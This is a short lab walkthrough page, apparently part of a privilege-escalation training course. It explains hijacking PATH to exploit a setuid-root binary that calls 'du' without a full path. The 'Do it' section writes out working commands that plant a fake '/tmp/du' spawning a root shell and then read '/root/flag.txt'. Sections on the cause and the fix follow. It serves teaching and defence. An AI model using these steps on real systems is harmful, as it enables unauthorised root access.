# C01 · Station C — PATH hijack · ★★☆☆

> [[Chapter-01-Overview]] · Previous: [[C01-Station-B-GTFOBins-python]] · Next: [[C01-Station-D-Command-Injection]]
> Host: `target-suid` · binary: `/usr/local/bin/logstats`
> Same bug, PATH chapter: [[C04-Station-A-SUID-PATH]]

`logstats` is setuid root and calls `du` with no folder. The first `du` on `PATH` runs as root.

## Spot it

```bash
ls -l /usr/local/bin/logstats
strings /usr/local/bin/logstats | grep du
```

The permission is `-rwsr-xr-x`. `strings` shows `du`, not `/usr/bin/du`.

## Do it

```bash
echo '#!/bin/sh' > /tmp/du
echo 'exec /bin/sh -p' >> /tmp/du
chmod +x /tmp/du
PATH=/tmp:$PATH /usr/local/bin/logstats
id
cat /root/flag.txt
```

The file must be executable, and it must be named `du`. `PATH=/tmp:$PATH` applies only to that one command.

## Why

The setuid bit makes `logstats` root. It asks the shell to run the word `du`. The shell searches `PATH` left to right. `/tmp` is first, so `/tmp/du` runs as root.

## Fix

Call `/usr/bin/du` inside the program. Drop the setuid bit if the tool does not need root.
